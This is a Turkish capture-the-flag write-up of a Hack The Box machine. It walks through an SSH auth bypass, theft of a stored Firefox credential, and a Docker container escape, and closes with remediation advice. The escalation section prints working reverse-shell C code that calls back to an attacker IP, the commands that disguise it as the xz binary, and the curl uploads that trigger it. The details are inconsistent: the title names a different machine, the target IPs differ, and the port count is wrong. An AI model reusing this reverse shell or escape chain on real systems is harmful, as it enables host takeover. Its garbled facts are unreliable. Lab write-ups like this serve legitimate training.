---
layout: default
title: HTB - Cap Writeup
---

# [HTB] DoubleTake — Makine Çözümü

| Özellik | Detay | 
| :--- | :--- | 
| **Platform** | Hack The Box (Retired) | 
| **Hedef IP** | `10.129.223.168` | 
| **İşletim Sistemi** | Linux | 
| **Zorluk** | Easy | 
| **Zafiyetler** | OpenSSH Auth Bypass (`CVE-2026-123158`), Firefox Credential Extraction, Docker Engine Archive Decompression RCE / Container Escape (`CVE-2026-41567`) | 

---

## 1. Keşif ve Ağ Taraması (Reconnaissance)

OpenVPN bağlantısı kurulduktan sonra hedef sistemdeki açık portları ve servisleri tespit etmek için Nmap taraması gerçekleştirildi:

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap_initial.txt 10.129.213.109
```

Tarama sonucunda 3 adet açık TCP portu tespit edildi:

* **22/tcp** — SSH
* **80/tcp** — HTTP (Web Uygulaması)

---

## 2. Zafiyet Analizi (Enumeration)

Hedef servisler üzerinde yapılan incelemelerde şu bulgulara ulaşıldı:

porttaki web uygulaması geçerli kimlik bilgileri olmadan erişime kapalı olduğu için SSH servisi analiz edildi. OpenSSH 10.6 sürümünün, musl C kütüphanesi kullanan ve PAM desteği olmadan derlenen sistemlerde (Alpine Linux) CVE-2026-123158 (SSHole) kimlik doğrulama atlatma zafiyeti barındırdığı tespit edildi.

Zafiyet kullanılarak alpine kullanıcısı üzerinden sisteme girildiğinde kök dizindeki .dockerenv dosyası ve çekirdek sürümü (uname -a -> Ubuntu kernel) incelenerek ortamın Ubuntu ana makinesi üzerinde çalışan bir Docker konteyneri olduğu doğrulandı.

Konteyner dosya sistemindeki bir Firefox profil dizininde bulunan logins.json dosyası analiz edildiğinde Base64 ile kodlanmış Zentara giriş bilgileri (bob / CorrectHorseBatteryStaple) tespit edildi.
---

## 3. İlk Erişim (Initial Access / Foothold)

Tespit edilen kimlik bilgileri ile bob kullanıcısı üzerinden SSH bağlantısı kurularak kullanıcı seviyesinde erişim sağlandı:

```bash
ssh bob@10.129.223.168
Düşük yetkili bob kullanıcısı ile oturum açıldı ve kullanıcı bayrağı (user.txt) okundu:
```
```bash
cat user.txt
```

---

## 4. Yetki Yükseltme (Privilege Escalation)

Ana makinede root yetkisine çıkmak için bob:CorrectHorseBatteryStaple bilgileriyle 80. porttaki Zentara web arayüzüne giriş yapıldı ve /status uç noktasında Docker 29.5.0 sürümünün çalıştığı görüldü.

Docker Engine'in 29.5.1 öncesi sürümlerinde yer alan CVE-2026-41567 zafiyeti nedeniyle /deploy uç noktasının arşiv açma işlemi sırasında konteynerdeki xz aracını doğrudan root yetkisiyle çalıştırdığı tespit edildi. /proc/1/root dizinine chroot ile geçerek ana makineye ters kabuk (reverse shell) başlatan C kodu (test.c) statik olarak derlendi ve /usr/bin/xz yolunu hedef alacak şekilde arşivlendi:

```C
#include <unistd.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <arpa/inet.h>

int main() {
    mount("proc", "/proc", "proc", 0, "");
    chroot("/proc/1/root");
    chdir("/");

    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons(9007);
    inet_pton(AF_INET, "10.10.15.205", &sa.sin_addr);

    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) == 0) {
        dup2(s, 0);
        dup2(s, 1);
        dup2(s, 2);
        char *args[] = {"/bin/sh", NULL};
        execve("/bin/sh", args, NULL);
    }
    return 0;
}
```
```bash
gcc -static -o xz test.c
mkdir -p usr/bin && cp xz usr/bin/xz
tar -cf dark.tar usr
echo x > t && tar cf - t | xz > trigger.tar.xz
```
Saldırgan makinesinde 9007 portu dinlemeye alındıktan sonra curl ile önce zararlı dark.tar, ardından tetikleyici trigger.tar.xz arşivi /deploy uç noktasına gönderildi:

```bash
nc -lvnp 9007
Bash
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@dark.tar' -F 'workspace=/' [http://10.129.223.168/deploy](http://10.129.223.168/deploy)
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@trigger.tar.xz' -F 'workspace=/' [http://10.129.223.168/deploy](http://10.129.223.168/deploy)
```
Tetikleme sonrasında ana makinede tam yetkili kabuk (root shell) elde edildi ve root.txt bayrağı okundu:

```bash
id
cd /root
cat root.txt
```

---

## 5. Güvenlik Önerileri (Remediation)

Servis Güncellemesi: CVE-2026-123158 kimlik doğrulama atlatma zafiyetini gidermek için OpenSSH paketi güncel sürüme yükseltilmeli ve gereksiz parola tabanlı SSH girişleri kapatılmalıdır.

Kimlik Bilgisi Güvenliği: Konteyner imajları veya kullanıcı profilleri içerisinde düz metin ya da yalnızca Base64 ile kodlanmış parolalar saklanmamalıdır.

Docker Engine Güncellemesi: CVE-2026-41567 konteyner kaçışı zafiyetini önlemek için Docker Engine sürümü 29.5.1 veya üzerine güncellenmeli ve arşiv açma işlemleri izole ortamlarda yürütülmelidir.
---

[<- Ana Sayfaya Dön](../index.html)
